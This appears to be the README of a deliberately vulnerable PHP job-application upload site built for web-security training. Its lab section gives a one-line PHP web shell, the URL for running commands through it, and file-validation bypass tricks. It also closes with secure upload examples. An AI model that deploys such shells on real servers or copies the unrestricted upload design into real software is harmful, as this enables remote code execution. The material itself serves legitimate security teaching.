# 🔥 PHP Web Security Learning Lab

## 🎯 Project Overview

**PHP Web Security Learning Lab** is a deliberately vulnerable CV upload portal designed for educational purposes in web application security. This project demonstrates real-world file upload vulnerabilities while maintaining a professional-looking interface that mimics actual job application platforms.

> ⚠️ **SECURITY DISCLAIMER**: This project contains intentional vulnerabilities for educational purposes. DO NOT deploy in production environments.

## 🚀 Features

### 🎨 Professional Interface
- **Realistic CV Upload Portal** with modern UI/UX
- **Responsive Design** that works on all devices
- **Professional Styling** mimicking actual recruitment platforms
- **User-Friendly Form** with comprehensive fields

### ⚠️ Intentional Vulnerabilities
- **Unrestricted File Upload** - Accepts PHP, HTML, PHTML files
- **Weak File Validation** - Easy to bypass security checks
- **Direct File Access** - Uploaded files accessible without authentication
- **Path Traversal** - Potential directory traversal vulnerabilities
- **No Input Sanitization** - Various injection possibilities

## 🛠️ Tech Stack

- **Backend**: PHP (with intentional security flaws)
- **Frontend**: HTML5, CSS3, JavaScript
- **Storage**: Local file system
- **Security**: Deliberately vulnerable for learning

## 📁 Project Structure

```
cv-upload-site/
├── index.php              # Main portal page
├── upload.php            # Vulnerable file upload handler
├── config.php            # Configuration file
├── style.css             # Professional styling
└── uploads/              # File upload directory
    ├── (user-uploaded files)
    └── (potential malicious files)
```

## 🎯 Learning Objectives

### 🔍 Vulnerability Analysis
- **File Upload Exploitation**
- **Web Shell Deployment**
- **Security Validation Bypass**
- **Remote Code Execution**
- **Path Traversal Attacks**

### 🛡️ Defense Strategies
- **Secure File Upload Practices**
- **Input Validation & Sanitization**
- **Proper File Type Verification**
- **Secure File Storage**
- **Access Control Implementation**

## 🚀 Quick Start

### Prerequisites
- PHP 7.0+
- Web server (Apache/Nginx) or PHP built-in server
- Write permissions for `uploads/` directory

### Installation
```bash
# Clone the repository
git clone https://github.com/taind345/PHP-web-for-Security-learning.git

# Navigate to project directory
cd PHP-web-for-Security-learning

# Start PHP development server
php -S localhost:8000

# Access the application
# Open http://localhost:8000 in your browser
```

## 🔬 Hands-On Labs

### Lab 1: Basic File Upload Exploit
1. Create a simple PHP web shell:
```php
<?php system($_GET['cmd']); ?>
```
2. Upload via the CV upload form
3. Access the shell at `/uploads/shell.php?cmd=whoami`

### Lab 2: Validation Bypass
- **Double Extension**: `shell.php.jpg`
- **Magic Byte Manipulation**
- **Content-Type Spoofing**

### Lab 3: Advanced Attacks
- **Directory Traversal**
- **Zip Slip Vulnerability**
- **Phar Deserialization**

## 🛡️ Security Measures (For Reference)

### Secure Implementation Examples
```php
// Proper file type validation
$allowed_types = ['image/jpeg', 'image/png', 'application/pdf'];
$finfo = finfo_open(FILEINFO_MIME_TYPE);
$mime_type = finfo_file($finfo, $uploaded_file);

// Secure file naming
$safe_filename = bin2hex(random_bytes(16)) . '.' . $allowed_extension;

// Storage outside web root
$storage_path = '/var/storage/uploads/' . $safe_filename;
```

## 📚 Educational Resources

### Recommended Learning Path
1. **Understand the vulnerabilities** in this project
2. **Practice exploitation** in controlled environment
3. **Learn secure coding practices**
4. **Implement proper security measures**

### Related Topics
- OWASP Top 10 Security Risks
- Web Application Firewalls (WAF)
- Security Headers Implementation
- Secure SDLC Practices

## 👥 Target Audience

- **Cybersecurity Students** - Learning web application security
- **Penetration Testers** - Practicing exploitation techniques
- **Web Developers** - Understanding security vulnerabilities
- **IT Educators** - Teaching secure coding practices
- **Security Researchers** - Testing detection methods

## ⚠️ Responsible Usage

### ✅ Permitted Uses
- [x] Educational environments
- [x] Security research
- [x] Penetration testing practice
- [x] Academic courses

### ❌ Prohibited Uses
- [ ] Production environments
- [ ] Malicious attacks
- [ ] Unauthorized testing
- [ ] Illegal activities



## 📜 License

This project is licensed for educational purposes. See LICENSE file for details.

## 👨💻 Author

**taind345**
- GitHub: [@taind345](https://github.com/taind345)
- Project: PHP Web Security Learning Lab

## 🌟 Acknowledgments

- Inspired by OWASP security guidelines
- Designed for cybersecurity education
- Built for hands-on learning experiences




